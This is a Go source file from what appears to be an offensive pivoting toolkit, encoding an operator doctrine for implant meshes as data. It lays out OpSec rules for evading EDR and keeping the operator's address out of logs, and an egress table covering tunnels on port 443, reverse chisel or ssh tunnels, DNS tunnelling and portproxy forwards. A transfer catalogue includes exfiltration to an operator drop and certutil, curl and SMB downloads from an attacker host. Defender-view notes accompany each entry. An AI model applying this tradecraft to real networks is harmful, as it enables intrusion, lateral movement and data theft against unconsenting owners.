package raccroute

// The pivot DOCTRINE: the order, the OpSec rules that follow from it, the egress shapes that
// decide which mechanism is even possible, and how to move a file once a hop exists.
//
// WHY ORDER IS A FEATURE AND NOT A README. Every expensive mistake in pivoting is an ordering
// mistake: a tunnel built before anybody checked whether the quietest option would have done;
// a second hop planned on top of an unverified first one, so the eventual failure has two
// possible causes; a teardown that never happens because the artefact list was never written
// down while it was being created. None of those are knowledge gaps — the operator knows all
// of it — they are sequence gaps. So the sequence is data here, with the cost of skipping each
// step attached, and the card and REPL render the same thing.
//
// WHAT THIS IS NOT. It is not a guarantee and it is not a checklist that proves anything. The
// planner cannot see a firewall (layer-3 belief, stated everywhere else in this package), so
// the egress table below is a set of SYMPTOMS and what they imply, not a detection. And every
// "does not bypass" line is there because the alternative — a list of mechanisms with no
// limits attached — reads as a promise that the next segment will fall too.

import "strings"

// DoctrinePhase is one ordered step of the sequence.
type DoctrinePhase struct {
	N    int    `json:"n"`
	Name string `json:"name"`
	// Do is what happens in this phase, in this repo's own commands where possible.
	Do []string `json:"do"`
	// Why is why it comes HERE, before the next one.
	Why string `json:"why"`
	// SkipCost is what going without it actually costs. This is the load-bearing field:
	// "best practice" convinces nobody, a named consequence does.
	SkipCost string `json:"skip_cost"`
	// Defender is what this phase looks like from the other side.
	Defender string `json:"defender"`
}

var doctrinePhases = []DoctrinePhase{
	{
		N: 1, Name: "Read before you touch",
		Do: []string{
			"route            — the exits the mesh has already observed, with their networks",
			"route plan <host:port> --mode on-peer   — no packets leave; this is arithmetic on what peers reported",
			"route learn <peer> <cidr>   — add an interface `recon` found that the mesh never traversed",
		},
		Why: "Everything the mesh already knows is free. A plan costs nothing and can be wrong " +
			"without consequence, which is the only phase where that is true.",
		SkipCost: "Picking an exit by proximity instead of by evidence. The planner refuses to " +
			"choose between equally-reported peers precisely because they are not equally quiet " +
			"— and one of them may sit on the TARGET's own segment, where your traffic is the " +
			"only unexpected thing on the wire.",
		Defender: "Nothing. This phase produces no packets at all.",
	},
	{
		N: 2, Name: "Choose the KIND of pivot — quietest first",
		Do: []string{
			"on-peer:  use <peer> ; <command>        — runs ON the rascal. Nothing is tunnelled.",
			"forward:  <command> --via <peer,…>      — only the nine commands that accept it",
			"tunnel:   socks start <exit> [--chain]  — only when YOUR OWN tooling must reach in",
		},
		Why: "These three are not interchangeable and they are not equally expensive. A peer " +
			"command is indistinguishable from that host doing its own work, because that host " +
			"IS doing it. A forwarded connection puts traffic on a host that never initiated " +
			"it. A tunnel adds a listener and a circuit on top.",
		SkipCost: "A tunnel nobody needed. The usual version of this: `socks start` plus " +
			"proxychains plus a scanner, to do something `recon` on the exit peer would have " +
			"done from the inside with no circuit and no local listener.",
		Defender: "on-peer: ordinary traffic from an ordinary host. forward: the forward peer's " +
			"host and EDR see connections it never started — that is the OPSEC trade, and it is " +
			"documented on every --via command. tunnel: a long-lived circuit, plus whatever " +
			"your tooling does at the far end, all from the exit peer's address.",
	},
	{
		N: 3, Name: "Verify ONE hop before you plan past it",
		Do: []string{
			"route test <host:port> [--chain …] --confirm   — ONE TCP connect, reply code → finding",
			"for a non-rascal hop: the tool's own verify phase (route tool <key> → VERIFY)",
		},
		Why: "A reachability answer is per port and per hop. `closed`, `network unreachable`, " +
			"`host unreachable` and `timeout` are four different findings, and the planner maps " +
			"them rather than collapsing them into \"failed\".",
		SkipCost: "Every later failure acquires two possible causes — the route or the tool — " +
			"and separating them afterwards costs more traffic than verifying would have. With " +
			"a tunnelling tool in the chain it gets worse: a half-up tunnel answers some " +
			"connections and not others.",
		Defender: "One connection attempt, attributable to the EXIT peer's host. That is the " +
			"whole cost, and it is why `route test` refuses to run without --confirm.",
	},
	{
		N: 4, Name: "Move only what you need, and pull rather than push",
		Do: []string{
			"download <remote> <local>        — over the mesh stream, from the peer",
			"smb get <remote> <local> [--via] — authenticated SMB, from a peer that has the route",
			"exfil <drop-url> <file>          — the TARGET uploads, mesh-independent, sealed by default",
		},
		Why: "A file that crosses the hop is the one artefact that persists after you leave. " +
			"Pulling over the mesh stream puts nothing on the target network that looks like a " +
			"transfer; pushing a tool onto a host leaves a file with your timestamp on it.",
		SkipCost: "Staging a whole toolkit on a jump host to run one command. Every binary you " +
			"put there is something to find, something to attribute and something to remove.",
		Defender: "Mesh transfers look like the implant's existing traffic. SMB transfers appear " +
			"as 5145 share access and file creation on the TARGET, from the peer's account. " +
			"`exfil` is an outbound HTTPS PUT from the target to an operator-controlled URL — " +
			"the most visible of the three on an egress-inspecting network.",
	},
	{
		N: 5, Name: "Work from the quietest position you have",
		Do: []string{
			"prefer a peer command over the same thing through a circuit",
			"through SOCKS: nmap -sT -Pn   (there is no ICMP and no raw socket in a SOCKS proxy)",
			"never -sU or -sS through a proxy: they silently do not work, and the empty result reads as a clean host",
		},
		Why: "The proxy changes what your tools can observe, not just where they come from. A " +
			"scan that cannot send ICMP and cannot use raw sockets produces a different answer " +
			"to the same question.",
		SkipCost: "Believing an empty result. A SYN scan through a SOCKS proxy is not a quiet " +
			"scan, it is no scan — and \"nothing open\" is the one finding that makes an " +
			"operator walk away from a reachable target.",
		Defender: "Volume and shape. A TCP-connect scan completes handshakes, so every probe is " +
			"a session the target logs, and all of them come from the exit peer at once.",
	},
	{
		N: 6, Name: "Tear down in reverse, and the list is the one you wrote while building",
		Do: []string{
			"socks stop                     — close the circuit",
			"route script <design> --teardown   — the generated per-hop cleanup for external tools",
			"netsh interface portproxy delete … / iptables -t nat -F … / remove staged binaries",
		},
		Why: "Artefacts come off in the opposite order they went on: the thing that depends on " +
			"the tunnel cannot be removed through it once it is closed. Two of the tools in the " +
			"catalogue leave CONFIGURATION rather than a process — netsh portproxy survives a " +
			"reboot, iptables nat rules survive until flushed — so \"I closed my terminal\" " +
			"removes nothing.",
		SkipCost: "A persistent port forward on somebody's jump host with your target's address " +
			"in it. It is evidence, it is attribution, and it keeps working for whoever finds it.",
		Defender: "A found artefact is worth more than a caught session: the session is over, " +
			"the portproxy entry names the next hop and the target port.",
	},
}

// Doctrine returns the ordered phases.
func Doctrine() []DoctrinePhase { return doctrinePhases }

// OpsecRule is one rule with the reason it exists and what obeying it costs — a rule with no
// cost attached is a rule nobody believes.
type OpsecRule struct {
	Rule string `json:"rule"`
	Why  string `json:"why"`
	Cost string `json:"cost"`
}

var opsecRules = []OpsecRule{
	{
		Rule: "Run ON the rascal before you forward THROUGH it.",
		Why: "A peer command is indistinguishable from that host doing its own work. A forwarded " +
			"connection is traffic on a host that never initiated it, which is exactly the " +
			"anomaly an EDR baseline is built to find.",
		Cost: "Only the nine --via commands and the peer command set are available on-peer; " +
			"your own tooling is not.",
	},
	{
		Rule: "Let the exit peer's address be the one in the target's logs, never yours.",
		Why: "That is the entire point of the chain. The one place this leaks is tooling that " +
			"ignores proxy settings — NetExec and several impacket scripts speak raw sockets, " +
			"which is why this repo routes them through proxychains explicitly.",
		Cost: "proxychains adds a dependency and swallows some error detail.",
	},
	{
		Rule: "One hop at a time, verified, before planning the next.",
		Why: "Reachability is per port and per hop. An unverified hop turns every later failure " +
			"into a question with two answers.",
		Cost: "One attributable connection per hop, from the exit peer.",
	},
	{
		Rule: "Count your listeners. Every one is an inbound surface on a host you do not own.",
		Why: "socat's forward is unauthenticated: anyone who finds the port gets the same route " +
			"you built. A chisel or gost SOCKS on the hop is worse — it is a general-purpose " +
			"proxy for whoever connects.",
		Cost: "Bind to 127.0.0.1 where the tool allows it and accept the extra hop, or accept " +
			"the exposure knowingly.",
	},
	{
		Rule: "Decide the egress SHAPE before you pick the tool.",
		Why: "A port-based filter, a mandatory HTTP proxy, a TLS-inspecting proxy and " +
			"DNS-only egress need four different mechanisms, and trying the wrong one is a " +
			"failed connection in somebody's log with your intent written on it.",
		Cost: "One careful look at what the host can already reach — usually from the host " +
			"itself, which is a peer command.",
	},
	{
		Rule: "A password on a command line is in the process list.",
		Why: "plink's -pw and several -p flags put a credential where every local user and every " +
			"EDR process-creation event can read it. The same is true of certutil URLs and " +
			"anything with a token in it.",
		Cost: "Key files, prompts, or an environment variable that the generated scripts require " +
			"rather than inline.",
	},
	{
		Rule: "Write the artefact down WHILE you create it.",
		Why: "The teardown list and the artefact list are the same list, and it is only correct " +
			"while you are building. Afterwards it is a reconstruction.",
		Cost: "Nothing. This one is free, which is why skipping it is the least defensible.",
	},
	{
		Rule: "Treat a DNS tunnel as the last resort it is.",
		Why: "It is the loudest mechanism in the catalogue: long, high-entropy subdomain queries " +
			"in volume are what every DNS-tunnel detection looks for, including the ones in this " +
			"repo's own detection/ directory.",
		Cost: "Where DNS is the only egress, the alternative is no egress — so the cost of the " +
			"rule is knowing you will probably be caught, and deciding anyway.",
	},
	{
		Rule: "Do not believe an empty scan result that came through a proxy.",
		Why: "SOCKS carries no ICMP and no raw sockets. -sS and -sU do not work through it, and " +
			"their silence looks exactly like a clean host.",
		Cost: "-sT -Pn is slower and completes handshakes the target logs.",
	},
	{
		Rule: "Prefer pulling a file over the mesh to pushing a tool onto the hop.",
		Why: "A staged binary is a file with your timestamp, your choice of name and your " +
			"intentions in it, sitting on a host somebody else administers.",
		Cost: "Mesh transfer needs a rascal on that host; a jump host you merely have " +
			"credentials for does not qualify.",
	},
}

// OpsecRules returns the rules.
func OpsecRules() []OpsecRule { return opsecRules }

// EgressShape maps an observed symptom to what it implies and what it does NOT solve. The
// last field is the one that keeps this from reading as a bypass list.
type EgressShape struct {
	Symptom string `json:"symptom"`
	Implies string `json:"implies"`
	// Mechanism is what can be done about it; InRepo names this repo's own where it applies.
	Mechanism string `json:"mechanism"`
	InRepo    string `json:"in_repo,omitempty"`
	// NotBypassed is mandatory. A mechanism without its limit is a promise.
	NotBypassed string `json:"not_bypassed"`
}

var egressShapes = []EgressShape{
	{
		Symptom: "Only certain destination ports leave the segment (usually 80/443).",
		Implies: "A stateless or port-based ACL. The filter does not read the payload, so the " +
			"port is the whole gate.",
		Mechanism: "Put the tunnel on the allowed port: `chisel server -p 443 --reverse`, " +
			"`gost -L=socks5://:443`, an ssh daemon listening on 443.",
		InRepo: "the implant dials out on the port you configured — it is already shaped this " +
			"way, which is why there is no firewall mode in this planner",
		NotBypassed: "TLS inspection, SNI filtering, or a proxy that demands real HTTP on 80. " +
			"Port 443 carrying something that is not TLS is a trivial detection for anything " +
			"that looks at the first bytes.",
	},
	{
		Symptom: "Direct outbound fails; everything must go through an HTTP proxy.",
		Implies: "An explicit proxy with authentication and logging. Your traffic will be in " +
			"that log, under a user.",
		Mechanism: "Use it as intended: HTTP CONNECT to the allowed port. gost speaks it; most " +
			"tools take http_proxy/HTTPS_PROXY.",
		InRepo: "`--proxy <url>` on exfil and the uTLS paths (CONNECT upstream, handshake still " +
			"end-to-end)",
		NotBypassed: "The proxy's log, its authentication, and its category/domain policy. You " +
			"are not bypassing the proxy, you are using it — with somebody's credentials.",
	},
	{
		Symptom: "TLS connections work but certificates are issued by an internal CA.",
		Implies: "An intercepting proxy. Everything inside the TLS session is read in clear by " +
			"the inspector.",
		Mechanism: "Nothing in this catalogue defeats this. The honest options are to carry " +
			"your own encryption INSIDE the inspected channel (which looks like an encrypted " +
			"blob in an HTTP body — anomalous but unreadable) or to pick a path that is not " +
			"inspected.",
		InRepo: "mesh traffic is sealed under the PSK, so an inspecting proxy sees ciphertext " +
			"rather than commands — it still sees the connection, the volume and the timing",
		NotBypassed: "Detection. Pinning, odd ALPN or a non-TLS payload on 443 make you MORE " +
			"visible here, not less. Content inspection is defeated; traffic analysis is not.",
	},
	{
		Symptom: "Only DNS resolves; no TCP egress at all.",
		Implies: "A segment whose only outbound path is the resolver.",
		Mechanism: "dnscat2 (external) — a tunnel over DNS, needing a domain whose NS points at " +
			"your server.",
		NotBypassed: "DNS logging, and it is the loudest mechanism available: long high-entropy " +
			"subdomains at volume. Expect the detections in this repo's own detection/sigma to " +
			"fire on it.",
	},
	{
		Symptom: "Nothing leaves this segment, but another host in it can reach out.",
		Implies: "Egress is permitted per host, not per segment.",
		Mechanism: "Pivot through the host that is allowed to: it does the dialling, you go " +
			"through it.",
		InRepo: "exactly what the mesh does — a rascal on the permitted host relays for peers " +
			"that cannot reach out, and `socks --chain` composes several of them",
		NotBypassed: "The need for a foothold on that host. This changes who dials, not whether " +
			"you have code running there.",
	},
	{
		Symptom: "Outbound works, inbound is blocked (NAT, or a one-way firewall).",
		Implies: "The normal case. Every listener you plan on the far side is unreachable.",
		Mechanism: "Reverse connections only: `chisel client … R:socks`, `ligolo agent " +
			"-connect`, `ssh -R`.",
		InRepo: "the implant dials out by design — this is the shape the whole mesh assumes, and " +
			"the reason the planner has no firewall mode",
		NotBypassed: "Egress inspection. A reverse tunnel is still an outbound connection, and a " +
			"long-lived one is more noticeable than a short one.",
	},
	{
		Symptom: "Several VLANs' broadcast traffic arrives on one interface.",
		Implies: "The port is a TRUNK, not an access port — deliberately (you are on a hypervisor " +
			"uplink, a phone's PC port, a monitoring port) or by misconfiguration.",
		Mechanism: "Read it before you touch it. The segments are already reaching you, so " +
			"host discovery across all of them costs nothing and sends nothing.",
		InRepo: "`netintel vlan arp` inventories the tags AND files each discovered host under " +
			"the VLAN its frames arrived on; `netintel cdp` names the native VLAN those untagged " +
			"frames belong to. Measured in scripts/test/live-test-vlan-trunk.sh: three VLANs and " +
			"their hosts, zero packets sent, no VLAN interface created",
		NotBypassed: "Reaching INTO a VLAN, which is a different act from seeing it. Sending " +
			"needs a tagged interface, and creating one is the loudest thing in this row: measured " +
			"7 frames leaking into an otherwise silent VLAN (MLDv2 reports, IPv6 DAD, a Router " +
			"Solicitation) the moment the link came up, versus 0 with disable_ipv6=1 set first. " +
			"Your MAC is in that VLAN's CAM table before you have sent anything of your own.",
	},
	{
		Symptom: "Two segments have no route to each other, but one host has a leg in both.",
		Implies: "Routed separation rather than filtering. The dual-homed host is the whole " +
			"bridge.",
		Mechanism: "Forward on that host: `iptables -t nat … DNAT` (Linux), `netsh interface " +
			"portproxy` (Windows), `socat TCP-LISTEN,fork`.",
		InRepo: "a rascal on the dual-homed host needs none of those — `recon`/`smb --via` reach " +
			"the second segment from its own interface, and `route learn` records that interface",
		NotBypassed: "A firewall BETWEEN the two legs, and the fact that both of these leave " +
			"persistent configuration: portproxy entries survive reboots, nat rules survive " +
			"until flushed.",
	},
	{
		Symptom: "The port is open from one host and filtered from another in the same subnet.",
		Implies: "Host-based filtering at the TARGET, or a microsegmentation policy keyed on the " +
			"source.",
		Mechanism: "Change the source: pivot via a host the target accepts. Nothing about the " +
			"path helps, because the decision is made at the destination.",
		InRepo: "`route plan --mode on-peer` exists for this: the question is which peer the " +
			"target accepts, not which route exists",
		NotBypassed: "Anything at all, if the policy is identity-based rather than address-based. " +
			"Then you need the identity, not the route.",
	},
	{
		Symptom: "The switch port goes dead, or lands in a quarantine VLAN.",
		Implies: "802.1X / NAC. This is not an egress shape, it is admission control.",
		Mechanism: "None of the mechanisms in this catalogue address it. Honest answer: work " +
			"from a host that is already admitted.",
		InRepo: "nothing that BYPASSES it — and the planner says so rather than offering a tool " +
			"that will not help. What exists is a way to find out BEFORE you touch the port: " +
			"`netintel dot1x` reports EAPOL/EAP activity, the supplicants and their identities, " +
			"receive-only. Seeing 802.1X is the difference between a known constraint and an hour " +
			"spent on tunnels; not seeing it proves nothing, because EAPOL is exchanged at link-up " +
			"and a port that authenticated before the listen window is silent",
		NotBypassed: "NAC. Listing it here is the point: an operator should not spend an hour " +
			"trying tunnels against an admission-control problem. Detecting it is not defeating " +
			"it, and an empty `netintel dot1x` is absence of evidence, not evidence of absence.",
	},
}

// EgressShapes returns the egress/segmentation table.
func EgressShapes() []EgressShape { return egressShapes }

// TransferOption is one way to move a file across a hop.
type TransferOption struct {
	Name string `json:"name"`
	Cmd  string `json:"cmd"`
	// InRepo marks this repo's own commands, which come first because they add the least.
	InRepo   bool   `json:"in_repo"`
	Why      string `json:"why"`
	Artefact string `json:"artefact"`
	Defender string `json:"defender"`
}

var transferOptions = []TransferOption{
	{
		Name: "mesh stream (pull)", Cmd: "download <remote-path> <local-path>", InRepo: true,
		Why: "The rascal reads the file and streams it over the existing mesh connection. " +
			"Nothing new is opened and nothing is staged.",
		Artefact: "a file read on the target; no new process, no new listener, no new connection.",
		Defender: "indistinguishable from the implant's existing traffic — the volume is the " +
			"only tell, and large files are the one case where that matters.",
	},
	{
		Name: "mesh stream (push)", Cmd: "upload <local-path> <remote-path>", InRepo: true,
		Why: "The other direction, for the rare case where something really must exist on the " +
			"host.",
		Artefact: "a FILE ON DISK with your timestamp and your choice of name — the artefact " +
			"that outlives the operation.",
		Defender: "file-creation telemetry (Sysmon 11) and whatever the AV/EDR makes of the " +
			"content. This is the loudest of the mesh options for exactly that reason.",
	},
	{
		Name: "authenticated SMB from a peer", Cmd: "smb get <remote> <local>   (or `--via <peer>`)",
		InRepo: true,
		Why: "Pull from a target the peer can reach, with credentials you already have. --via " +
			"lets a peer with no route borrow one.",
		Artefact: "an authenticated SMB session to the target and a read of the file.",
		Defender: "5140/5145 share and detailed-file access on the TARGET, under the account " +
			"used — not under the implant. That is an attribution decision, not a detail.",
	},
	{
		Name: "out-of-band exfil (target → drop)", Cmd: "exfil <drop-url> <target-file>", InRepo: true,
		Why: "The target itself PUTs the file to a drop you control. Mesh-independent, so it " +
			"survives the mesh being closed, and sealed under the PSK by default.",
		Artefact: "an outbound HTTPS request from the target to an operator-controlled URL.",
		Defender: "the most visible of these on an egress-inspecting network: a host uploading " +
			"to an unfamiliar destination is a standard DLP trigger. --raw makes it plaintext " +
			"at rest on the drop, which is why sealing is the default.",
	},
	{
		Name: "scp / sftp over the ssh hop", Cmd: "scp -o ProxyJump=<USER>@<PIVOT_IP> <file> <USER>@<TARGET>:<path>",
		Why:      "If the hop is already an ssh hop, this needs no new channel and no new tool.",
		Artefact: "auth log entries on every hop in the chain, plus the file at the far end.",
		Defender: "ordinary ssh file transfer — quiet on the network, obvious in the logs of " +
			"each hop it passes.",
	},
	{
		Name: "existing shell, base64 over stdin", Cmd: "base64 -w0 <file>   # then paste/echo | base64 -d > <path>",
		Why: "Opens NOTHING. Where a channel already exists, this is the smallest possible " +
			"addition — and for small files it is the right answer.",
		Artefact: "a very long command line in the shell history and in process-creation " +
			"telemetry.",
		Defender: "EDR process-creation events with a huge encoded argument are a well-known " +
			"pattern; fine for a few kilobytes, a bad idea for a binary.",
	},
	{
		Name: "python http server + curl", Cmd: "python3 -m http.server <LPORT>   # then: curl -O http://<ATTACKER_IP>:<LPORT>/<file>",
		Why: "The universal fallback. Works everywhere, needs nothing.",
		Artefact: "a listener on YOUR side, an inbound fetch from the target, and the file on " +
			"disk.",
		Defender: "plain HTTP to an unusual internal address, with the filename in the URL and " +
			"in the proxy log if there is one.",
	},
	{
		Name: "Windows LOLBin download", Cmd: "certutil -urlcache -split -f http://<ATTACKER_IP>:<LPORT>/<file> <file>",
		Why: "No upload needed on a Windows hop — the binary is already there and signed.",
		Artefact: "the file, plus certutil's URL cache, plus a signed-binary-with-network " +
			"process event.",
		Defender: "one of the most heavily signatured LOLBin invocations there is. bitsadmin " +
			"and the PowerShell download cradles are in the same category: known, and watched.",
	},
	{
		Name: "impacket smbserver", Cmd: "impacket-smbserver share . -smb2support   # then: copy \\\\<ATTACKER_IP>\\share\\<file> .",
		Why: "A share on your side that Windows can simply copy from, with no tooling on the " +
			"target.",
		Artefact: "an outbound SMB session from the target to YOUR host.",
		Defender: "outbound SMB to a non-domain address is anomalous almost everywhere, and the " +
			"authentication attempt hands over a Net-NTLM hash of whatever account tried it — " +
			"yours is not the only side that learns something here.",
	},
}

// TransferOptions returns the transfer catalogue, this repo's own first.
func TransferOptions() []TransferOption { return transferOptions }

// DoctrineSummary is the one-paragraph version, for the top of a card or a plan.
func DoctrineSummary() string {
	var names []string
	for _, p := range doctrinePhases {
		names = append(names, p.Name)
	}
	return strings.Join(names, " → ")
}
